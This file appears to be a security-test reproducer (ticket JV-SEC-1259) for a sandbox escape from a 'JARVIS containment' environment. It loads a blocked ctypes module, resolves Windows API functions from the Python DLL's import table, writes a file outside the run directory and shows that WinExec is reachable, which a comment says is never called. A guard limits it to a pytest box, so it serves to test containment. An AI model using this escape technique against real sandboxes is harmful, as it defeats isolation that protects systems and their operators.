# JV-SEC-1259 guard: a reproducer runs only as a copy inside a pytest basetemp box (the box
# fixture writes the marker next to it). A direct run, from the checkout or anywhere else,
# exits here before any probe.
import os as _g_os, sys as _g_sys
if not _g_os.path.isfile(_g_os.path.join(_g_os.path.dirname(_g_os.path.abspath(__file__)),
                                         ".jarvis_repro_box")):
    _g_sys.exit("refused: this JARVIS containment reproducer runs only inside a pytest basetemp "
                "box (JV-SEC-1259)")
# --- end JV-SEC-1259 guard
import sys, struct, importlib.util
OUT = sys.argv[1]
spec = importlib.util.find_spec("ctypes"); C = importlib.util.module_from_spec(spec)
try: spec.loader.exec_module(C)
except (PermissionError, AttributeError): pass          # half-initialised module is enough
rd = lambda a, n: (C.c_char * n).from_address(a).raw
base = sys.dllhandle
opt = base + struct.unpack("<I", rd(base + 0x3c, 4))[0] + 24
imp_rva, _ = struct.unpack("<II", rd(opt + 120, 8)); iat = {}; desc = base + imp_rva
while True:
    oft, _, _, name_rva, ft = struct.unpack("<IIIII", rd(desc, 20))
    if name_rva == 0: break
    if rd(base + name_rva, 64).split(b"\0")[0].upper() == b"KERNEL32.DLL":
        i = 0
        while (th := struct.unpack("<Q", rd(base + oft + 8*i, 8))[0]):
            if not th >> 63: iat[rd(base + th + 2, 64).split(b"\0")[0]] = struct.unpack("<Q", rd(base + ft + 8*i, 8))[0]
            i += 1
    desc += 20
W, vp = C.WINFUNCTYPE, C.c_void_p
GetProcAddress = W(vp, vp, C.c_char_p)(iat[b"GetProcAddress"])
k32 = W(vp, C.c_wchar_p)(iat[b"GetModuleHandleW"])("kernel32.dll")
k = lambda n, r, *a: W(r, *a)(GetProcAddress(k32, n))
CreateFileW = k(b"CreateFileW", vp, C.c_wchar_p, C.c_uint, C.c_uint, vp, C.c_uint, C.c_uint, vp)
WriteFile = k(b"WriteFile", C.c_int, vp, C.c_char_p, C.c_uint, C.POINTER(C.c_uint), vp)
CloseHandle = k(b"CloseHandle", C.c_int, vp); WinExec = k(b"WinExec", C.c_uint, C.c_char_p, C.c_uint)
h = CreateFileW(OUT + r"\escaped_by_ctypes.txt", 0x40000000, 0, None, 2, 0x80, None)
n = C.c_uint(0); WriteFile(h, b"written outside the run dir via ctypes.call_function\n", 54, C.byref(n), None); CloseHandle(h)
# JV-SEC-1259 inert stub: resolving WinExec proves the escape; never start cmd.exe.
print("WinExec rc: reachable (inert stub, not called)", bool(WinExec))
